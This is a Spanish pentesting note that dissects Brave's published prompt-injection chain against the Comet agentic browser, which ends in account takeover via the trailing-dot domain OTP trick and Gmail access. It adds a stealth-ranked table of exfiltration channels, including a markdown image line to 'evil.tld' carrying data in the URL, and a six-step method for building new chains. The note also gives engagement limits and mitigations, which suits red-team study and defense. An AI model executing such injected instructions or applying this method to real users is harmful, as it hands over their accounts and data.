---
tags:
  - IA/Red-Team
  - IA
  - IA/LLM
  - IA/Agentes
  - Pentesting/Post-Explotacion
Descripción: "La cadena de Comet paso a paso: de resumir una página a tomar la cuenta, con el truco del punto final en el dominio para forzar un OTP nuevo"
Fecha de actualización: 2026-12-09
Nota previa: "[[02 - La serie de Brave, cinco casos documentados]]"
Nota siguiente: "[[04 - Computer-use y agentes de escritorio]]"
Area: "[[Navegadores agénticos.base|Navegadores agénticos]]"
---

<mark style="background: #ADCCFFA6;">La inyección es el primitivo; el hallazgo es la cadena.</mark> Y la cadena de referencia —la que Brave publicó contra Comet en agosto de 2025— merece estudiarse paso a paso, porque cada eslabón es una técnica reutilizable y el conjunto enseña cómo se construye impacto con las capacidades que estos productos tienen por diseño.

# La cadena de Comet, paso a paso

```mermaid
graph TD
    A["Victima pulsa<br/>Resumir esta pagina"] --> B["El comentario de Reddit<br/>(tras spoiler) entra en el prompt"]
    B --> C["1 · Navega a perplexity.ai/account/details<br/>y extrae el correo de la victima"]
    C --> D["2 · Navega a perplexity.ai./account<br/>(PUNTO FINAL) y pide login con ese correo"]
    D --> E["El servicio envia un OTP<br/>al correo de la victima"]
    E --> F["3 · Navega a gmail.com<br/>(sesion ya abierta) y lee el OTP"]
    F --> G["4 · Exfiltra correo + OTP<br/>respondiendo al comentario de Reddit"]
    G --> H["Toma de control de la cuenta"]
    style A fill:#ffb86c
    style D fill:#8000e1,color:#fff
    style H fill:#ff5582,color:#fff
```

Todo ocurre *"sin ninguna intervención adicional del usuario"* después de pulsar "resumir".

**Paso 1 · El correo, desde la propia sesión.** El agente navega a la página de cuenta del usuario y lee su dirección. <mark style="background: #FFB8EBA6;">No es una fuga: es una lectura autorizada hecha por una entidad autorizada, con la intención de otro.</mark> Es el punto donde se ve que el control ausente es la procedencia de la instrucción y no el acceso.

**Paso 2 · El truco del punto final.** El payload navega a `perplexity.ai.` — **con punto terminal**. Es un FQDN distinto de `perplexity.ai` para el navegador, así que <mark style="background: #FFB86CA6;">las cookies de sesión existentes no se envían y se fuerza un flujo de login nuevo</mark>, que es lo que el atacante necesita para que se emita un OTP. Es un detalle de pentest web clásico reutilizado dentro de una cadena agéntica, y es lo que separa una PoC que funciona de una que se queda en teoría.

**Paso 3 · El OTP, desde otra sesión.** El agente va a Gmail, donde el usuario ya está autenticado, y lee el código. <mark style="background: #FF5582A6;">Aquí se consuma el salto entre orígenes que el modelo de seguridad del navegador existe para impedir</mark> — y no hay violación de SOP porque no hay código ejecutándose en un origen: hay un agente leyendo.

**Paso 4 · La exfiltración, por el canal de entrada.** Responde al mismo comentario de Reddit. Elegante: no hace falta infraestructura del atacante, no hay petición a un dominio sospechoso, y el canal de salida es el mismo por el que entró el payload.

# El catálogo de canales de salida

Ese último punto generaliza. Lo que hay que buscar en un objetivo, ordenado por sigilo:

| Canal | Cómo | Sigilo |
| - | - | - |
| **Escribir en la misma plataforma** | Responder al comentario, editar el documento, comentar el ticket | <mark style="background: #FFB86CA6;">Máximo: ninguna petición a dominio externo</mark> |
| **Imagen con el dato en la URL** | `![](https://evil.tld/p?d=<dato>)` renderizada por el cliente | Alto: es una carga de imagen |
| **Enlace markdown que el agente presenta** | El usuario hace clic | Medio, requiere interacción |
| **Formulario de la propia aplicación** | Un campo de búsqueda, un formulario de contacto | Alto |
| **DNS** | Subdominio con el dato | Alto, si el agente resuelve nombres arbitrarios |
| **Petición directa** | `fetch()` a un dominio del atacante | <mark style="background: #FF5582A6;">Bajo: es lo que cualquier detección busca</mark> |

El de la imagen es el que más se usa y el que más se olvida mitigar: si el cliente renderiza markdown con imágenes de dominios arbitrarios, hay un canal de exfiltración GET sin interacción. Es el mismo mecanismo de [[06 - EchoLeak y la exfiltración zero-click|EchoLeak]], y la mitigación es una CSP sobre lo que el cliente renderiza — concreta, barata y casi nunca implementada.

# Construir una cadena propia

El método, que es el de [[00 - Anatomía de una cadena de explotación|cualquier cadena]] aplicado aquí:

1. **Inventariar sesiones activas.** Pedir al agente que liste las pestañas o que diga en qué servicios está autenticado el usuario. Esa lista es el mapa.
2. **Buscar el dato de más valor** alcanzable con esas sesiones: un correo, un token en una página de configuración, una clave de API en un panel, una cookie si el agente puede ejecutar JavaScript.
3. **Buscar el eslabón de recuperación de cuenta.** Es el patrón que hace graves estas cadenas: casi todo servicio tiene un flujo de recuperación por correo, y el agente tiene acceso al correo. <mark style="background: #8000E1A6;">Con acceso al buzón, la recuperación de contraseña de **cualquier** servicio es alcanzable.</mark>
4. **Resolver la autenticación de segundo factor.** El truco del punto final para forzar un OTP, o directamente leer el código del buzón.
5. **Elegir el canal de salida** por sigilo, de la tabla de arriba.
6. **Medir qué requiere confirmación** y qué ve el usuario al confirmar.

> [!danger]+ El límite en un engagement
> Esta cadena termina en control de una cuenta real. <mark style="background: #FF5582A6;">Se ejecuta **solo** contra cuentas de prueba creadas para el engagement, nunca contra la cuenta de un empleado</mark>, y el flujo de recuperación se dispara solo sobre buzones del alcance — un OTP enviado a un buzón real es una acción sobre un sistema de un tercero (el proveedor de correo).
>
> La variante segura, que demuestra lo mismo: parar en el paso 3 con un dato inocuo. "El agente leyó la dirección de correo de la cuenta y la escribió en una página de tercero a instancias de esa página" ya prueba el cruce de sesiones y la exfiltración, sin tocar ninguna credencial.

# Lo que las mitigaciones actuales hacen

Para la parte de recomendaciones, con lo que los fabricantes han desplegado:

- **Modo desconectado** (Atlas): el agente opera sin las sesiones del usuario. <mark style="background: #FFB8EBA6;">Es la mitigación que de verdad funciona, porque elimina el privilegio en lugar de intentar filtrar la instrucción</mark> — y por eso también elimina la mitad de la utilidad del producto.
- **Pausa al cambiar de pestaña** (el *Watch Mode* de Atlas pausa *"si te alejas de la pestaña con información sensible"*): obliga a que el usuario esté mirando. Rompe la parte autónoma de la cadena, no la inyección.
- **Listas de sitios permitidos**: acota a dónde puede navegar el agente. Eficaz contra el paso 3 (ir a Gmail), si la lista es realmente restrictiva.
- **Confirmación por acción sensible**: útil solo si el usuario ve la acción real y no un resumen ([[05 - Envenenamiento del plan y del consenso]]).

El orden de recomendación: **reducir privilegio** antes que **filtrar contenido**. Lo primero funciona; lo segundo es el problema que los tres proveedores declaran abierto.

## Fuentes

- [Brave · *Agentic Browser Security: Indirect Prompt Injection in Perplexity Comet*](https://brave.com/blog/comet-prompt-injection/) — 20-ago-2025; la cadena completa, el truco del punto terminal en el dominio y la ausencia de intervención adicional del usuario (consultado 2026-12-09).
- [OpenAI · *Prompt injections*](https://openai.com/index/prompt-injections/) — 7-nov-2025; el modo desconectado y el *Watch Mode* de Atlas.
- El catálogo de canales de salida ordenado por sigilo, el método de construcción de cadena en seis pasos, el encuadre de la recuperación de cuenta como eslabón clave, los límites de engagement y el orden de recomendación son propios.
